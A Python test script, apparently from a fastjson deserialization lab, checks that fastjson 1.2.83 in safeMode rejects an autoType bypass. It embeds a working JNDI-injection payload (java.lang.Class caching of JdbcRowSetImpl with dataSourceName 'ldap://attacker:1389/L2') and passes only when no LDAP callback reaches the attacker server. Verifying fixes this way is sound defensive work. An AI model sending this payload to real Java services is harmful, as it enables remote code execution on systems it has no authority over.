#!/usr/bin/env python3
"""
L4 · 修复对照 —— fastjson 1.2.83 + safeMode（端口 19602）

safeMode 不是"再加一条黑名单"，而是直接关掉整个 autoType 机制：
任何 @type 都会被拒绝，连 java.lang.Class 这种入口类也不行。
所以 L3 的绕过 payload 在这里应该连 LDAP 回连都产生不了。

这一关是反向判据：打不通才是通过。

判据：attacker 不出现 ldap_search；目标响应明确报 safeMode / autoType 拒绝。
"""

import time

from _util import post_json, reset, get_events, has_search, result

PORT = 19602
PAYLOAD = {
    "a": {
        "@type": "java.lang.Class",
        "val": "com.sun.rowset.JdbcRowSetImpl",
    },
    "b": {
        "@type": "com.sun.rowset.JdbcRowSetImpl",
        "dataSourceName": "ldap://attacker:1389/L2",
        "autoCommit": True,
    },
}


def run():
    reset()
    resp = post_json(PORT, PAYLOAD)
    events = get_events()
    # 给 JNDI 一点宽限期：safeMode 下 lookup 根本不会发生，
    # 但若实现有偏差，回连会在几十毫秒内到达。
    time.sleep(1)
    events = get_events()
    no_ldap = not has_search(events)
    # 响应里应该出现 ERROR，且 detail 提到 safeMode 或 autoType
    rejected = "ERROR" in resp and (
        "safeMode" in resp or "autoType" in resp.lower())
    ok = no_ldap and rejected
    detail = "LDAP回连=%s | 拒绝提示=%s | 响应 %.90s" % (
        not no_ldap, rejected, resp.replace("\n", " "))
    return result("L4 修复/1.2.83", ok, detail)


if __name__ == "__main__":
    raise SystemExit(0 if run() else 1)
